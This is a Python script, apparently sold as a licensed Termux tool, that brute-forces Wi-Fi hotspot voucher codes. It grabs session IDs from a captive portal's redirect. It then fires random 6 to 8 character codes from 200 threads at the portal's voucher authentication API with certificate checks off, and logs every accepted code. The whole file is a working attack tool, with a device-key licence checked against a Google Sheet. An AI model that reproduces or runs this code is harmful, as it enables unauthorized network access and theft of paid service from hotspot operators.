import requests
import random
import string
import time
import os
import threading
import re
import sys
import urllib3
import json
import subprocess
import hashlib
from queue import Queue, Empty
from urllib.parse import urlparse, parse_qs, urljoin
from datetime import datetime

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ==============================
# CONFIGURATION
# ==============================
# Google Sheet ID ကို မူလအတိုင်း ထားရှိပါသည်
SHEET_ID = "1FsutOwXOK5wF9xYMOaOE6DJO_TqwipcGv_tSyXN6LeM"
SHEET_CSV_URL = f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/export?format=csv&gid=0"
CACHE_FILE = ".sys_cache_scanner.json"
CURRENT_EXPIRY_DISPLAY = "Syncing..."

HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
    'Connection': 'keep-alive'
}

NUM_THREADS = 200 
SESSION_POOL_SIZE = 500
PER_SESSION_MAX = 5000
SAVE_PATH = "valid_codes.txt"

session_pool = Queue()
valid_codes = []
valid_lock = threading.Lock()
file_lock = threading.Lock()
DETECTED_BASE_URL = None
TOTAL_TRIED = 0
TOTAL_HITS = 0
CURRENT_CODE = ""
START_TIME = time.time()
stop_event = threading.Event()
CODE_LENGTH = 6 
CHAR_SET = string.digits 

# Colors
cyan = "\033[1;36m"
magenta = "\033[1;35m"
white = "\033[1;37m"
green = "\033[1;32m"
red = "\033[1;31m"
yellow = "\033[1;33m"
reset = "\033[0m"

# ===============================
# STABLE KEY SYSTEM (FROM GOOD.PY)
# ===============================
def get_system_key():
    """
    good.py ပါ logic အတိုင်း hardware info များကိုသုံး၍ 
    Termux reinstall လုပ်သော်လည်း Key မပြောင်းစေရန် ပြုလုပ်ထားသည်
    """
    try:
        cpu = subprocess.check_output("getprop ro.board.platform", shell=True).decode().strip()
        serial = subprocess.check_output("getprop ro.serialno", shell=True).decode().strip()
        model = subprocess.check_output("getprop ro.product.model", shell=True).decode().strip()
        
        combined = f"STABLE-{cpu}-{serial}-{model}"
        final_hash = hashlib.sha256(combined.encode()).hexdigest().upper()
        return f"TK-{final_hash[:10]}"
    except:
        return "TK-UNKNOWN-ID"

def save_cache(key, expiry):
    try:
        with open(CACHE_FILE, "w") as f:
            json.dump({"key": key, "expiry": expiry, "last_check": str(datetime.now())}, f)
    except: pass

def load_cache():
    if os.path.exists(CACHE_FILE):
        try:
            with open(CACHE_FILE, "r") as f: return json.load(f)
        except: return None
    return None

def validate_time(expiry_str):
    global CURRENT_EXPIRY_DISPLAY
    try:
        if expiry_str.upper() == "LIFETIME":
            CURRENT_EXPIRY_DISPLAY = "LIFETIME"
            return True, "Success"
        expiry_date = datetime.strptime(expiry_str, "%Y-%m-%d %H:%M")
        now = datetime.now()
        if now < expiry_date:
            remaining = expiry_date - now
            CURRENT_EXPIRY_DISPLAY = f"{remaining.days}d {remaining.seconds // 3600}h"
            return True, "Active"
        else:
            CURRENT_EXPIRY_DISPLAY = "EXPIRED"
            return False, "Expired"
    except:
        CURRENT_EXPIRY_DISPLAY = "LIFETIME"
        return True, "Success"

def validate_key_remote():
    global CURRENT_EXPIRY_DISPLAY
    my_key = get_system_key()
    try:
        response = requests.get(SHEET_CSV_URL, timeout=8)
        if response.status_code == 200:
            lines = response.text.strip().split('\n')
            for line in lines:
                data = line.split(',')
                if len(data) >= 2:
                    sheet_key = data[0].strip().strip('"')
                    expiry_str = data[1].strip().strip('"')
                    if sheet_key == my_key:
                        is_ok, msg = validate_time(expiry_str)
                        if is_ok:
                            save_cache(my_key, expiry_str)
                            return True, msg
                        return False, "Key Expired"
            return False, "Key Not Found"
    except:
        cache = load_cache()
        if cache and cache['key'] == my_key:
            return validate_time(cache['expiry'])
    return False, "Sync Error"

# ===============================
# SCANNER ENGINE
# ===============================
def get_sid_from_gateway():
    global DETECTED_BASE_URL
    s = requests.Session()
    s.headers.update(HEADERS)
    test_url = "http://connectivitycheck.gstatic.com/generate_204"
    try:
        r1 = s.get(test_url, allow_redirects=True, timeout=5, verify=False)
        portal_url = r1.url
        path_match = re.search(r"location\.href\s*=\s*['\"]([^'\"]+)['\"]", r1.text)
        next_url = urljoin(portal_url, path_match.group(1)) if path_match else portal_url
        r2 = s.get(next_url, timeout=5, verify=False)
        final_url = r2.url
        parsed = urlparse(final_url)
        DETECTED_BASE_URL = f"{parsed.scheme}://{parsed.netloc}"
        sid = parse_qs(parsed.query).get('sessionId', [None])[0]
        return sid
    except: return None

def session_refiller():
    while not stop_event.is_set():
        try:
            if session_pool.qsize() < SESSION_POOL_SIZE:
                sid = get_sid_from_gateway()
                if sid:
                    session_pool.put({'sessionId': sid, 'left': PER_SESSION_MAX})
            time.sleep(0.3)
        except: time.sleep(1)

def worker_thread():
    global TOTAL_TRIED, TOTAL_HITS, CURRENT_CODE
    thr_session = requests.Session()
    thr_session.headers.update(HEADERS)
    
    while not stop_event.is_set():
        try:
            if not DETECTED_BASE_URL:
                time.sleep(1); continue
            try: slot = session_pool.get(timeout=1)
            except Empty: continue
            
            sid = slot.get('sessionId')
            code = ''.join(random.choices(CHAR_SET, k=CODE_LENGTH))
            CURRENT_CODE = code
            
            target_api = f"{DETECTED_BASE_URL}/api/auth/voucher/"
            payload = {'accessCode': code, 'sessionId': sid, 'apiVersion': 1}
            
            r = thr_session.post(target_api, json=payload, timeout=5, verify=False)
            TOTAL_TRIED += 1
            
            if "true" in r.text.lower():
                with valid_lock:
                    if code not in valid_codes:
                        valid_codes.append(code)
                        TOTAL_HITS += 1
                        save_locally(code, sid)
            
            slot['left'] -= 1
            if slot['left'] > 0: session_pool.put(slot)
        except: pass

def save_locally(code, sid):
    ts = datetime.now().strftime("%H:%M:%S")
    try:
        with file_lock:
            with open(SAVE_PATH, "a") as f: 
                f.write(f"[{ts}] Code: {code} | SID: {sid}\n")
    except: pass

# ===============================
# DATA MANAGEMENT & MENU
# ===============================
def manage_saved_codes():
    while True:
        os.system('clear')
        print(f"{magenta}--- SAVED CODES MANAGEMENT ---{reset}")
        print(f"{white}1. View Saved Codes (ရှာထားသော code များကြည့်ရန်)")
        print(f"{red}2. Clear All Data (အကုန်ဖျက်ရန်)")
        print(f"{white}3. Back to Menu (နောက်သို့ပြန်သွားရန်)")
        choice = input(f"{cyan}\nSelect Option: {reset}")
        
        if choice == '1':
            if os.path.exists(SAVE_PATH):
                with open(SAVE_PATH, 'r') as f:
                    print(f"\n{green}{f.read()}{reset}")
            else:
                print(f"{yellow}No saved codes found.{reset}")
            input("\nPress Enter to continue...")
        elif choice == '2':
            confirm = input(f"{red}Delete all saved codes? (y/n): {reset}")
            if confirm.lower() == 'y':
                if os.path.exists(SAVE_PATH): os.remove(SAVE_PATH)
                print(f"{green}Data cleared successfully!{reset}")
                time.sleep(1)
        elif choice == '3':
            break

def live_dashboard():
    last_auth_sync = 0
    while not stop_event.is_set():
        if time.time() - last_auth_sync > 300: # 5 min sync
            is_ok, _ = validate_key_remote()
            if not is_ok:
                stop_event.set()
                print(f"\n{red}[!] Access Denied.{reset}")
                sys.exit()
            last_auth_sync = time.time()

        os.system('clear')
        elapsed = time.time() - START_TIME
        speed = TOTAL_TRIED / elapsed if elapsed > 0 else 0
        
        print(f"""{magenta}
   ┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
   ┃   ⚡ ULTRA FAST VOUCHER SCANNER ⚡           ┃
   ┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛{reset}
{cyan}    [ DEVICE KEY ] : {white}{get_system_key()}
{cyan}    [ TIME LEFT  ] : {yellow}{CURRENT_EXPIRY_DISPLAY}
{white}    ----------------------------------------------------
{white}    [+] Target URL : {yellow}{DETECTED_BASE_URL}
{white}    [>] TRIED      : {yellow}{TOTAL_TRIED:,}
{white}    [>] FOUND      : {green}{TOTAL_HITS}
{white}    [>] SPEED      : {cyan}{speed:.2f} codes/sec
{white}    [>] CURRENT    : {magenta}{CURRENT_CODE}{reset}
""")
        time.sleep(1)

def show_menu():
    global CODE_LENGTH, CHAR_SET
    while True:
        os.system('clear')
        print(f"""{magenta}
      ____  ____  ____  ____  ____  ____ 
     ||C ||||O ||||D ||||E ||||X ||||! ||
     ||__||||__||||__||||__||||__||||__||
     |/__\||/__\||/__\||/__\||/__\||/__\|{reset}
{cyan}    [ MAIN MENU ]{reset}
{white}
    1. Scan 6 Digit Codes
    2. Scan 7 Digit Codes
    3. Scan 8 Digit Codes
    4. Scan 6 Digit (Mix Letters/Numbers)
    5. Manage Saved Codes (View/Delete)
    6. Exit{reset}
""")
        choice = input(f"{cyan}    Select: {reset}")
        if choice == '1': 
            CODE_LENGTH = 6; CHAR_SET = string.digits; break
        elif choice == '2': 
            CODE_LENGTH = 7; CHAR_SET = string.digits; break
        elif choice == '3': 
            CODE_LENGTH = 8; CHAR_SET = string.digits; break
        elif choice == '4':
            CODE_LENGTH = 6; CHAR_SET = string.ascii_lowercase + string.digits; break
        elif choice == '5':
            manage_saved_codes()
        elif choice == '6':
            print(f"{yellow}Goodbye!{reset}")
            sys.exit()

if __name__ == "__main__":
    try:
        ok, message = validate_key_remote()
        if not ok:
            os.system('clear')
            print(f"\n{red}Access Denied: {message}{reset}")
            print(f"{cyan}Your Key:{reset} {white}{get_system_key()}{reset}")
            sys.exit()

        show_menu()
        threading.Thread(target=session_refiller, daemon=True).start()
        threading.Thread(target=live_dashboard, daemon=True).start()
        for _ in range(NUM_THREADS):
            threading.Thread(target=worker_thread, daemon=True).start()
        while True: time.sleep(1)
    except KeyboardInterrupt:
        stop_event.set()
        print(f"\n{red}[!] Stopping...{reset}")
